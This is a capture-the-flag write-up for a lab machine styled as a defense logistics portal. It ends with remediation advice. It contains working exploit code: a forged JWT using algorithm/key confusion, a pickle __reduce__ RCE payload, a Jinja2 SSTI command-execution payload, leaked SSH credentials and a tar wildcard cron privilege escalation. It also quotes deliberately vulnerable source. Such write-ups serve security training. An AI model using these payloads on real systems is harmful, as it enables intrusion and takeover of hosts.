# Merebe Defense System

## Mission

> A forward logistics detachment has gone quiet on the encrypted channel. The last transmission before the blackout referenced "irregular sync traffic" on Mereb Defense Systems' asset-tracking portal the same system that tells command where every unit's equipment actually is. HQ needs eyes inside before the next resupply window, and the portal is the only way in they have.
>
> The duty officer who built this thing was confident enough to publish how the portal verifies its own sessions, "for integration partners." Command suspects that confidence was misplaced.
>
> Your orders: get inside the perimeter, find out who's actually touching the sync pipeline, and determine whether this detachment's chain of custody can still be trusted all the way to the top.

**Target (VPN):** `10.231.30.166`  
**LHOST (given):** `10.231.30.190` (actual VPN interface used: `10.200.0.78` on `buna-lab`)  
**WireGuard config:** `/home/psycho/Downloads/buna-lab.conf`

---

## Recon

### VPN / Connectivity

```bash
sudo wg-quick up /home/psycho/Downloads/buna-lab.conf
# buna-lab: 10.200.0.78/32, endpoint 195.201.32.126:51820
# route: 10.224.0.0/12, 10.200.0.1/32
```

`10.231.30.166` routed through `buna-lab`.

### Port Scan

```bash
nmap -sS -Pn -T4 -p- --min-rate 1000 10.231.30.166
```

| Port | State | Service |
|---|---:|---|
| 2381/tcp | open | SSH (OpenSSH 9.2p1 Debian) |
| 6281/tcp | open | HTTP (Werkzeug/2.2.2 Python/3.11.2) |
| 8990/tcp | open | custom TCP (pickle sync service) |

Port 6281 served the **Mereb Defense Systems** asset-tracking portal.

---

## 1) Perimeter Breach — Portal Session Verification (JWT Key Confusion)

### Portal Surface

- `GET /` — landing page (Mereb Defense Systems)
- `GET /login` — analyst sign-in form
- `GET /dashboard` — client-side dashboard shell
- `POST /api/login` — JSON login, returns JWT, stored as `localStorage.mereb_token`
- `GET /api/units/<unit>/manifest` — requires Bearer token (unit-scoped)
- `GET /admin` — requires Bearer token with `role=admin`
- `GET /api/public-key.pem` — **published RSA public key** ("for integration partners")

Dashboard JS decoded the JWT payload client-side and requested:

```js
fetch(`/api/units/${claims.unit}/manifest`, { headers: { Authorization: `Bearer ${token}` } })
```

### Session Verification Flaw (Published Key + HS256 Legacy Compat)

The server exposed its public key at `/api/public-key.pem` and used it in a broken legacy verification path (`/opt/mereb/app/app.py`):

```python
with open("/opt/mereb/keys/jwt_private.pem", "rb") as f:
    PRIVATE_KEY = f.read()
with open("/opt/mereb/keys/jwt_public.pem", "rb") as f:
    PUBLIC_KEY = f.read()

def decode_token(token):
    header_b64, payload_b64, sig_b64 = token.split(".")
    header = json.loads(b64url_decode(header_b64))
    alg = header.get("alg", "RS256")
    if alg == "RS256":
        return jwt.decode(token, PUBLIC_KEY, algorithms=["RS256"])
    if alg == "HS256":
        # Legacy compat path ... reuses the RSA *public* key PEM as the HMAC secret
        signing_input = f"{header_b64}.{payload_b64}".encode()
        expected = hmac.new(PUBLIC_KEY, signing_input, hashlib.sha256).digest()
        expected_b64 = base64.urlsafe_b64encode(expected).rstrip(b"=").decode()
        if not hmac.compare_digest(expected_b64, sig_b64):
            raise jwt.InvalidSignatureError("bad signature")
        return json.loads(b64url_decode(payload_b64))
    raise jwt.InvalidAlgorithmError("unsupported alg")
```

**Vulnerability:** Algorithm/key confusion. Because the RSA public key is publicly published, anyone can sign an arbitrary HS256 token using the public PEM as the HMAC secret and the server accepts it.

### Forged Admin Token

```python
import base64, json, hmac, hashlib, requests

pub = requests.get('http://10.231.30.166:6281/api/public-key.pem').content
def b64url(data):
    if isinstance(data,str): data=data.encode()
    return base64.urlsafe_b64encode(data).rstrip(b'=').decode()

header = {"alg":"HS256","typ":"JWT"}
payload = {"user":"admin","role":"admin","unit":"UNIT-01"}
h = b64url(json.dumps(header,separators=(',',':')))
p = b64url(json.dumps(payload,separators=(',',':')))
msg = f"{h}.{p}".encode()
sig = base64.urlsafe_b64encode(hmac.new(pub, msg, hashlib.sha256).digest()).rstrip(b'=').decode()
tok = f"{h}.{p}.{sig}"
print(tok)
```

### Admin / Manifest Access (Evidence)

```bash
curl -H "Authorization: Bearer <FORGED_HS256>" http://10.231.30.166:6281/admin
```

```json
{"message":"Welcome, admin.","note":"See /api/units/UNIT-01/manifest for the vendor-sync engineering note.","units":["UNIT-01","UNIT-07"]}
```

```bash
curl -H "Authorization: Bearer <FORGED_HS256>" http://10.231.30.166:6281/api/units/UNIT-01/manifest
```

```json
{
  "name": "Mereb HQ - Logistics Command",
  "note": "Internal engineering note: the vendor asset-sync listener on 8990 accepts a Python pickle-serialized SyncRecord object, no signature check yet (ticket MRB-412, deprioritized). Sample record below was used for the UNIT-07 migration.",
  "sample_sync_record_b64": "gASVKQAAAAAAAAB9lCiMBHVuaXSUjAdVTklULTA3lIwGYWN0aW9ulIwHbWlncmF0ZZR1Lg=="
}
```

UNIT-07 manifest: `Forward Logistics Detachment 7 / "Nothing notable."`

**Perimeter result:** full admin/manifest access obtained; sync pipeline implementation details leaked by the portal itself.

---

## 2) Sync Pipeline — Unauthenticated Pickle Deserialization (RCE)

### Service Identification

Port 8990 accepted raw bytes and attempted to unpickle them:

```text
$ printf 'GET / HTTP/1.0\r\n\r\n' | nc 10.231.30.166 8990
sync error: A load persistent id instruction was encountered,
but no persistent_load function was specified.
```

Source (`/opt/mereb/app/vendor_sync.py`, recovered post-foothold):

```python
class Handler(socketserver.BaseRequestHandler):
    def handle(self):
        chunks = []
        self.request.settimeout(5)
        try:
            while True:
                chunk = self.request.recv(65536)
                if not chunk:
                    break
                chunks.append(chunk)
        except OSError:
            pass
        data = b"".join(chunks)
        try:
            # Vendor sync protocol: unauthenticated pickle.loads over the wire, no signature check
            # (ticket MRB-412). Unpickling an attacker-controlled __reduce__ payload runs arbitrary
            # code as this process's own user.
            record = pickle.loads(data)
            self.request.sendall(f"synced: {record}\n".encode())
        except Exception as exc:
            self.request.sendall(f"sync error: {exc}\n".encode())

with Server(("0.0.0.0", 8990), Handler) as server:
    server.serve_forever()
```

### RCE Proof (Command Output via `synced:` Response)

The service reflects the unpickled object in the response (`synced: {record}`), so a pickle `__reduce__` returning command output gives a clean exfil channel.

```python
import socket, pickle

class R:
    def __reduce__(self):
        return (eval, ("__import__('os').popen('id').read()",))

s = socket.socket(); s.settimeout(10)
s.connect(('10.231.30.166', 8990))
s.sendall(pickle.dumps(R()))
print(s.recv(4096).decode())
s.close()
```

Result:

```text
synced: uid=999(sync-svc) gid=999(sync-svc) groups=999(sync-svc)
```

### Breach Flag

```text
/opt/mereb/.breach_flag (sync-svc:sync-svc 0600)
bunabyte{mereb_sync_unpickles_whatever_you_send}
```

**Sync pipeline finding:** The sync pipeline is directly touchable by any network client. No authentication, no signature/integrity check, raw `pickle.loads()` on attacker-controlled bytes. This is an active RCE path, not just “irregular traffic.”

---

## 3) Internal Pivot — Report Engine SSTI (report-svc) -> Ops Credentials

### Process / Service Layout (from foothold)

```text
root        11  /usr/sbin/cron -f
sync-svc    12  /usr/bin/python3 /opt/mereb/app/app.py            (portal, :6281)
report-svc  13  /usr/bin/python3 /opt/mereb/app/report_engine.py  (127.0.0.1:7443)
root        14  sshd: /usr/sbin/sshd -D -e                        (:2381)
sync-svc    15  /usr/bin/python3 /opt/mereb/app/vendor_sync.py    (sync, :8990)
```

### Report Engine Vulnerability

`/opt/mereb/app/report_engine.py`:

```python
@app.get("/report")
def report():
    name = request.args.get("name", "Unit Readiness Report")
    # Internal-only tool (bound to 127.0.0.1): ... rendered through Jinja2 with no
    # sandboxing ... SSTI/RCE for anyone who can already reach loopback.
    return render_template_string(f"<h1>{name}</h1><p>Generated by Mereb Report Engine.</p>")
```

### SSTI Confirmation (via local access through sync RCE)

```bash
curl -sS 'http://127.0.0.1:7443/report?name={{7*7}}'
# <h1>49</h1><p>Generated by Mereb Report Engine.</p>
```

RCE as `report-svc`:

```text
{{cycler.__init__.__globals__.os.popen('id').read()}}
-> uid=998(report-svc) gid=998(report-svc) groups=998(report-svc)
```

### Credential Leak (Ops Password)

`/opt/report-engine/config.ini` (root:report-svc, readable by report-svc):

```ini
user = surafel
password = Surafel#Ops2025!
```

This matches the intended chain indicator: *"report engine leaks the ops password"*.

---

## 4) User Access — SSH as `surafel`

Leaked credentials were valid for SSH on port 2381:

```bash
ssh -p 2381 surafel@10.231.30.166
# password: Surafel#Ops2025!
```

```text
uid=1000(surafel) gid=1000(surafel) groups=1000(surafel)
```

### User Flag

```text
/home/surafel/user.txt (root:root 0644)
bunabyte{mereb_report_engine_leaks_the_ops_password}
```

---

## 5) Root Escalation — Tar Wildcard Injection in Root Cron

### Cron / Script

`/etc/cron.d/mereb-sync`:

```cron
* * * * * root /bin/bash /opt/mereb/scripts/nightly-sync.sh
```

`/opt/mereb/scripts/nightly-sync.sh`:

```bash
#!/bin/bash
cd /opt/mereb/assets || exit 0
tar czf "/opt/mereb/backups/assets-$(date +%s).tar.gz" * 2>/dev/null
```

Permissions:

```text
drwxrwxr-x 2 root surafel 4096 /opt/mereb/assets
```

**Vulnerability:** Root cron runs `tar` with an unquoted wildcard in a directory writable by `surafel`. Tar checkpoint options can be injected via filenames.

### Exploitation

As `surafel` in `/opt/mereb/assets`:

```bash
cat > /tmp/pwn.sh << 'SCRIPT'
#!/bin/bash
cp /root/root.txt /tmp/root_flag.txt
chmod 644 /tmp/root_flag.txt
SCRIPT
chmod +x /tmp/pwn.sh
cp /tmp/pwn.sh /opt/mereb/assets/pwn.sh
touch -- '--checkpoint=1'
touch -- '--checkpoint-action=exec=sh pwn.sh'
```

After the next cron minute, root executed the planted checkpoint action:

```text
-rw-r--r-- 1 root root 49 /tmp/root_flag.txt
```

### Root Flag

```text
bunabyte{mereb_tar_wildcard_runs_what_you_plant}
```

---

## Flags

| Flag | Value | Location / Path |
|---|---|---|
| Breach | `bunabyte{mereb_sync_unpickles_whatever_you_send}` | `/opt/mereb/.breach_flag` |
| User | `bunabyte{mereb_report_engine_leaks_the_ops_password}` | `/home/surafel/user.txt` |
| Root | `bunabyte{mereb_tar_wildcard_runs_what_you_plant}` | `/root/root.txt` |

---

## Chain of Custody Assessment (Mission Answer)

**Can this detachment's chain of custody be trusted all the way to the top? No. It is fully compromised.**

| Layer | Trust Break | Evidence |
|---|---|---|
| Portal session trust | JWT key confusion using published public key as HS256 secret | `/api/public-key.pem` + `decode_token()` HS256 legacy path; forged admin token accepted |
| Portal data exposure | Admin/manifest leaks internal sync implementation details | UNIT-01 manifest discloses unauthenticated pickle sync on 8990 + sample record |
| Sync pipeline | Unauthenticated `pickle.loads()` RCE as `sync-svc` | Raw TCP payload executed command, returned output (`id`, flag read) |
| Internal reporting | SSTI in loopback report engine as `report-svc` | Jinja2 `render_template_string` on unsanitized `name`; command execution |
| Operator identity | Ops credentials leaked from report-engine config | `surafel / Surafel#Ops2025!` in `/opt/report-engine/config.ini`; SSH successful |
| Root / top of chain | Privileged cron tar wildcard injection | Root cron runs `tar ... *` in surafel-writable `/opt/mereb/assets`; root flag exfiltrated |

### Who is touching the sync pipeline?

- **Legitimate component:** `vendor_sync.py` (`sync-svc`) listens on `0.0.0.0:8990` for “vendor sync” records.
- **Actual exposure:** **any unauthenticated network actor** can touch it. The protocol performs no authentication and no integrity verification, and deserializes arbitrary pickle objects, resulting in code execution in the `sync-svc` context.
- **Operational impact:** An attacker touching the sync pipeline can execute commands as `sync-svc`, read JWT signing material (`/opt/mereb/keys/jwt_private.pem`), forge portal sessions, pivot through internal services, and compromise host-level custody up to root. Synced asset/manifest records cannot be considered authentic.

### Recommended Remediation

1. **Disable pickle-over-network immediately.** Replace with authenticated, schema-validated JSON/protobuf and signature verification (HMAC/mTLS) for sync records.
2. **Fix JWT verification.** Remove HS256 legacy path; enforce RS256 only via library verification; never use public key material as an HMAC secret.
3. **Unpublish/rotate keys and credentials.** Rotate JWT keys, surafel password, and any derived tokens after incident response.
4. **Fix report engine.** Remove `render_template_string` on user input; use static templates with escaped variables; keep service least-privileged.
5. **Fix privileged backup job.** Do not run `tar *` in writable dirs; use `--null -T`, explicit file lists, safe ownership/permissions, and no group-writable root-operated directories.
6. **Network hardening.** Bind sync service to localhost or management network only; firewall 8990/7443; restrict SSH.
7. **IR actions.** Audit logs/backups/artifacts for tampering, review cron/supervisor/file integrity, and treat all detachment manifests as untrusted until rebuilt from verified sources.
